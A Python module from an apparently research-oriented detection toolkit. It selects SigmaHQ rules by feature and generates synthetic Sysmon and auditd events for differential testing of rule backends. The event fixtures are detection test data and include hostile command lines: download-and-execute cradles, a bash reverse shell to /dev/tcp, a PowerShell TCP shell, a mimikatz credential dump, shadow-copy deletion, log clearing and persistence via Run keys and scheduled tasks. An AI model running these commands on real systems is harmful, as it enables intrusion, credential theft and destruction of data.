"""Stratified SigmaHQ corpus selector & canonical differential event generator (E2, E4-E7)."""

from __future__ import annotations

import json
import random
from pathlib import Path
from typing import Any

from sigtrans.oracle import canonical_json_hash

FIXED_TS = "2026-12-15T12:00:00Z"


def validate_event_against_schema(ev: dict[str, Any], schema_fields: dict[str, Any]) -> None:
    """Strictly verify canonical event conforms to frozen schema (no impossible fields)."""
    if "event_id" not in ev or not isinstance(ev["event_id"], str):
        raise ValueError("Missing or invalid event_id")
    if "event_ts" not in ev or not isinstance(ev["event_ts"], str):
        raise ValueError("Missing or invalid event_ts")
    for k, v in ev.items():
        if k not in schema_fields:
            raise ValueError(f"Field {k!r} not in canonical schema")
        spec = schema_fields[k]
        if v is None:
            if not spec.get("nullable", True):
                raise ValueError(f"Non-nullable field {k!r} is None")
            continue
        t = spec["type"]
        if t in ("keyword", "string", "timestamp") and not isinstance(v, str):
            raise ValueError(f"Field {k!r} expected str, got {type(v).__name__}")
        if t == "integer" and (isinstance(v, bool) or not isinstance(v, int)):
            raise ValueError(f"Field {k!r} expected int, got {type(v).__name__}")
        if t == "boolean" and not isinstance(v, bool):
            raise ValueError(f"Field {k!r} expected bool, got {type(v).__name__}")
        if t == "array<string>" and not (
            isinstance(v, list) and all(x is None or isinstance(x, str) for x in v)
        ):
            raise ValueError(f"Field {k!r} expected list[str|None], got {v!r}")
        if t == "object" and not isinstance(v, dict):
            raise ValueError(f"Field {k!r} expected dict, got {type(v).__name__}")


def select_stratified_real_rules(
    matrix_jsonl: Path,
    schema_json: Path,
    out_path: Path,
) -> dict[str, Any]:
    """Select all schema-covered SigmaHQ rules and build a stratified high-risk subset."""
    schema_fields = json.loads(schema_json.read_text(encoding="utf-8"))["fields"]
    allowed_fields = set(schema_fields.keys())

    covered: list[dict[str, Any]] = []
    with matrix_jsonl.open(encoding="utf-8") as f:
        for line in f:
            rec = json.loads(line)
            if rec.get("kind") != "single_event":
                continue
            rfields = set(rec["features"]["fields"])
            # Include keyword-only rules (rfields empty) OR fully schema-covered rules
            if not rfields.issubset(allowed_fields):
                continue
            ok_backends = [
                b for b, c in rec["compiled"].items() if c.get("status") == "OK"
            ]
            if len(ok_backends) < 2:
                continue
            covered.append(rec)

    selected_by_path: dict[str, dict[str, Any]] = {}

    def _add(rec: dict[str, Any], stratum: str) -> None:
        p = rec["path"]
        if p not in selected_by_path:
            r_copy = dict(rec)
            r_copy["strata"] = [stratum]
            selected_by_path[p] = r_copy
        elif stratum not in selected_by_path[p]["strata"]:
            selected_by_path[p]["strata"].append(stratum)

    # Take ALL covered rules with high-risk semantics
    for rec in covered:
        feat = rec["features"]
        mods = set(feat["modifiers"])
        if feat["has_null"]:
            _add(rec, "null")
        if feat["has_empty_str"]:
            _add(rec, "empty_str")
        if feat["has_regex"]:
            _add(rec, "regex")
        if "cidr" in mods:
            _add(rec, "cidr")
        if "windash" in mods:
            _add(rec, "windash")
        if "fieldref" in mods:
            _add(rec, "fieldref")
        if feat["has_wildcard"]:
            _add(rec, "wildcard")

    # Add up to 80 negation rules
    neg_count = 0
    for rec in covered:
        if rec["features"]["has_negation"] and neg_count < 80:
            _add(rec, "negation")
            neg_count += 1

    # Add up to 60 high-frequency process/powershell/registry/all rules
    other_count = 0
    for rec in covered:
        if rec["path"] in selected_by_path:
            continue
        feat = rec["features"]
        if feat["category"] in ("process_creation", "ps_script", "registry_set", "file_event"):
            _add(rec, "core_detection")
            other_count += 1
            if other_count >= 60:
                break

    selected = list(selected_by_path.values())
    out_path.parent.mkdir(parents=True, exist_ok=True)
    with out_path.open("w", encoding="utf-8") as f:
        for rec in selected:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")

    return {
        "total_schema_covered_rules": len(covered),
        "stratified_selected_rules": len(selected),
        "strata_counts": {
            s: sum(1 for r in selected if s in r["strata"])
            for s in ["null", "empty_str", "regex", "cidr", "windash", "fieldref", "wildcard", "negation", "core_detection"]
        },
    }


def build_canonical_event_batch(schema_json: Path, seed: int = 20261215) -> list[dict[str, Any]]:
    """Build deterministic canonical event batch covering E4-E7 + realistic Sysmon/auditd shapes."""
    schema_fields = json.loads(schema_json.read_text(encoding="utf-8"))["fields"]
    rng = random.Random(seed)
    raw_events: list[dict[str, Any]] = []

    def add(ev: dict[str, Any]) -> None:
        idx = len(raw_events)
        doc = {"event_id": f"ev_{seed}_{idx:04d}", "event_ts": FIXED_TS}
        doc.update(ev)
        validate_event_against_schema(doc, schema_fields)
        raw_events.append(doc)

    # 1. Realistic malicious & benign Windows Sysmon-like baseline + E4 null/missing/empty matrix
    base_cmds = [
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBuAHYAbwBrAGUA", "C:\\Windows\\System32\\cmd.exe"),
        ("C:\\Windows\\System32\\cmd.exe", "cmd.exe /c certutil -urlcache -split -f http://10.20.30.40/payload.exe C:\\Users\\Public\\p.exe", "C:\\Windows\\explorer.exe"),
        ("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe C:\\Users\\Public\\evil.dll,DllRegisterServer", "C:\\Windows\\System32\\svchost.exe"),
        ("C:\\Windows\\System32\\reg.exe", "reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d C:\\Temp\\a.exe /f", "C:\\Windows\\System32\\cmd.exe"),
        ("C:\\Windows\\System32\\schtasks.exe", "schtasks /create /tn \"SyncTask\" /tr \"powershell -ep bypass -f C:\\ProgramData\\s.ps1\" /sc onlogon /ru SYSTEM", "C:\\Windows\\System32\\services.exe"),
        ("C:\\Windows\\System32\\mshta.exe", "mshta.exe javascript:a=GetObject(\"script:https://evil.example/a?x=1&y=2\").Exec()", "C:\\Windows\\System32\\winword.exe"),
        ("C:\\Windows\\System32\\bitsadmin.exe", "bitsadmin /transfer myjob /download /priority high https://cdn.example.org/bin/tool.exe C:\\Windows\\Temp\\tool.exe", "C:\\Windows\\System32\\cmd.exe"),
        ("C:\\Windows\\System32\\wmic.exe", "wmic process call create \"powershell.exe -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://192.168.10.5/a')\"", "C:\\Windows\\System32\\cmd.exe"),
        ("C:\\Windows\\System32\\curl.exe", "curl.exe -s -L http://172.16.45.9:8080/stage2.sh -o /tmp/s.sh", "C:\\Windows\\System32\\bash.exe"),
        ("C:\\Windows\\System32\\whoami.exe", "whoami /all", "C:\\Windows\\System32\\cmd.exe"),
    ]

    # E4 matrix over ParentImage / User / OriginalFileName / IntegrityLevel / Tags
    for img, cmd, pimg in base_cmds:
        # Variant A: full populated fields
        add({
            "EventID": 1,
            "Image": img,
            "OriginalFileName": img.rsplit("\\", 1)[-1],
            "CommandLine": cmd,
            "ParentImage": pimg,
            "ParentCommandLine": pimg,
            "User": "CORP\\alice",
            "IntegrityLevel": "High",
            "CurrentDirectory": "C:\\Windows\\System32\\",
            "Tags": ["process", "sysmon"],
            "ProcessMetadata": {"pid": 4100 + len(raw_events), "signed": True, "signer": "Microsoft"},
        })
        # Variant B: ParentImage / User MISSING (collector omitted optional field)
        add({
            "EventID": 1,
            "Image": img,
            "CommandLine": cmd,
        })
        # Variant C: ParentImage / User explicitly NULL
        add({
            "EventID": 1,
            "Image": img,
            "OriginalFileName": None,
            "CommandLine": cmd,
            "ParentImage": None,
            "User": None,
            "IntegrityLevel": None,
            "Tags": None,
        })
        # Variant D: Empty strings & empty arrays
        add({
            "EventID": 1,
            "Image": img,
            "OriginalFileName": "",
            "CommandLine": cmd,
            "ParentImage": "",
            "User": "",
            "IntegrityLevel": "",
            "Tags": [],
        })

    # 2. E5 Tokenization, paths, URLs, flags, newlines, backslashes, Unicode
    e5_cases = [
        {"EventID": 1, "Image": "C:\\Windows\\System32\\powershell.exe", "CommandLine": "powershell.exe -NoProfile\n-EncodedCommand SQBuAHYAbwBrAGUA", "ScriptBlockText": "Write-Host '1'\nInvoke-Expression $x\nreturn"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\powershell.exe", "CommandLine": "powershell.exe /EncodedCommand SQBuAHYAbwBrAGUA"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\powershell.exe", "CommandLine": "powershell.exe \u2013EncodedCommand SQBuAHYAbwBrAGUA"},
        {"EventID": 1, "Image": "C:\\Program Files\\Vendor App\\tool-v1.2.exe", "CommandLine": "\"C:\\Program Files\\Vendor App\\tool-v1.2.exe\" --listen=8080 --token=abc/def?g=1"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c echo \\\\10.0.0.5\\share\\evil.exe"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c straße.exe --flag"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c STRASSE.EXE --flag"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c İstanbul.exe"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\net.exe", "CommandLine": "net user administrator /active:yes"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\net1.exe", "CommandLine": "net1 localgroup administrators bob /add"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\vssadmin.exe", "CommandLine": "vssadmin.exe delete shadows /all /quiet"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\wevtutil.exe", "CommandLine": "wevtutil cl Security"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\bcdedit.exe", "CommandLine": "bcdedit /set {default} recoveryenabled No"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\nltest.exe", "CommandLine": "nltest /domain_trusts /all_trusts"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\mimikatz.exe", "CommandLine": "mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit", "Tags": ["admin", None, "cred_dump"]},
    ]
    for ev in e5_cases:
        add(ev)

    # 3. E6 Registry, File, Network, CIDR, Fieldref, Auditd, Boolean/Numeric edge cases
    e6_e7_cases = [
        {"EventID": 13, "Image": "C:\\Windows\\regedit.exe", "TargetObject": "HKLM\\SYSTEM\\CurrentControlSet\\Services\\EvilSvc\\ImagePath", "Details": "C:\\Temp\\evil.exe -k netsvcs"},
        {"EventID": 13, "Image": "C:\\Windows\\System32\\reg.exe", "TargetObject": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Persist", "Details": "\"C:\\Users\\Public\\run.exe\""},
        {"EventID": 11, "Image": "C:\\Windows\\System32\\cmd.exe", "TargetFilename": "C:\\Windows\\System32\\drivers\\etc\\hosts"},
        {"EventID": 11, "Image": "C:\\Windows\\System32\\powershell.exe", "TargetFilename": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\init.lnk"},
        {"EventID": 3, "Image": "C:\\Windows\\System32\\powershell.exe", "Initiated": True, "SourceIp": "10.0.1.15", "SourcePort": 51234, "DestinationIp": "172.16.0.5", "DestinationPort": 443, "DestinationHostname": "raw.githubusercontent.com"},
        {"EventID": 3, "Image": "C:\\Windows\\System32\\svchost.exe", "Initiated": False, "SourceIp": "192.168.1.50", "SourcePort": 445, "DestinationIp": "172.32.0.1", "DestinationPort": 8443},
        {"EventID": 3, "Image": "C:\\Windows\\System32\\curl.exe", "Initiated": True, "SourceIp": "192.168.1.77", "SourcePort": 60001, "DestinationIp": "10.10.20.5", "DestinationPort": 80},
        {"EventID": 3, "Image": "C:\\Windows\\System32\\curl.exe", "Initiated": True, "SourceIp": "192.168.1.78", "SourcePort": 60002, "DestinationIp": "172.16.999.1", "DestinationPort": 80},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\powershell.exe", "CommandLine": "powershell.exe /NoP /EncodedCommand SQBuAHYAbwBrAGUA"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\powershell.exe", "CommandLine": "powershell.exe SW52b2tlLUV4cHJlc3Npb24="},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c whoami  /all"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c echo listen=8080"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\powershell.exe", "CommandLine": "powershell.exe Invoke-Expression $x"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\powershell.exe", "CommandLine": "powershell.exe invoke-expression $x"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c whoami /all"},
        {"EventID": 4104, "ScriptBlockText": "Write-Host 'start'\nInvoke-Expression $cmd"},
        {"EventID": 3, "Image": "C:\\Windows\\System32\\cmd.exe", "Initiated": True, "SourceIp": "10.10.10.10", "DestinationIp": "8.8.8.8", "DestinationPort": 53, "QueryName": "sub.evil-c2.example.com"},
        {"EventID": 7, "Image": "C:\\Windows\\System32\\notepad.exe", "ImageLoaded": "C:\\Windows\\System32\\amsi.dll", "Signed": "false", "Company": "Unknown"},
        {"EventID": 10, "SourceImage": "C:\\Temp\\dumper.exe", "TargetImage": "C:\\Windows\\System32\\lsass.exe", "GrantedAccess": "0x1010", "CallTrace": "C:\\Windows\\SYSTEM32\\ntdll.dll+9d244|UNKNOWN(000001)"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\cmd.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c whoami", "User": "NT AUTHORITY\\SYSTEM"},
        {"EventID": 1, "Image": "C:\\Windows\\System32\\cmd.exe", "ParentImage": "C:\\Windows\\System32\\CMD.EXE", "CommandLine": "cmd.exe /c set"},
        {"type": "EXECVE", "a0": "/bin/bash", "a1": "-c", "CommandLine": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "Image": "/usr/bin/bash"},
        {"type": "SYSCALL", "a0": "python3", "a1": "-c", "CommandLine": "python3 -c \"import pty; pty.spawn('/bin/sh')\"", "Image": "/usr/bin/python3"},
        {"EventID": 4104, "ScriptBlockText": "$client = New-Object System.Net.Sockets.TCPClient('10.1.2.3',4444);\nIEX ($s)", "User": "CORP\\admin"},
        {"EventID": 4688, "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -decode encoded.txt decoded.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "User": "Admin"},
        {"EventID": 4688, "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -decode encoded.txt decoded.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "User": "admin"},
    ]
    for ev in e6_e7_cases:
        add(ev)

    # 4. Deterministic fuzzed mutations (E2) over wildcards, slashes, newlines, nulls, arrays
    fuzz_tokens = ["*", "?", "*.*", "\\\\", "\\n", "\n", " ", "  ", "'", "\"", "/", "-", "--", ".*", "^", "$", "(a)", "[0-9]", ""]
    for i in range(40):
        tok1 = rng.choice(fuzz_tokens)
        tok2 = rng.choice(["powershell", "cmd.exe", "Invoke-Expression", "admin", "10.0.0.1", "evil.exe"])
        ev: dict[str, Any] = {
            "EventID": rng.choice([1, 3, 11, 13, 4688]),
            "Image": f"C:\\Windows\\{tok2}",
            "CommandLine": f"proc {tok1}{tok2}{rng.choice(fuzz_tokens)}end",
            "Tags": rng.choice([[], ["x"], [None, tok2], ["a", "b"]]),
        }
        u_state = rng.choice(["missing", "null", "empty", "val"])
        if u_state == "null":
            ev["User"] = None
        elif u_state == "empty":
            ev["User"] = ""
        elif u_state == "val":
            ev["User"] = f"user_{tok1}"
        add(ev)

    return raw_events


if __name__ == "__main__":
    schema_p = Path("schema/canonical_schema_v1.json")
    stats = select_stratified_real_rules(
        Path("results/e1_compile_matrix/e1_compile_matrix.jsonl"),
        schema_p,
        Path("results/e2_corpus_selected.jsonl"),
    )
    batch = build_canonical_event_batch(schema_p)
    batch_path = Path("data/canonical_batch_v1.jsonl")
    batch_path.parent.mkdir(parents=True, exist_ok=True)
    with batch_path.open("w", encoding="utf-8") as f:
        for ev in batch:
            f.write(json.dumps(ev, ensure_ascii=False) + "\n")
    print("Selection stats:", json.dumps(stats, indent=2))
    print("Canonical batch size:", len(batch), "batch_hash:", canonical_json_hash(batch))
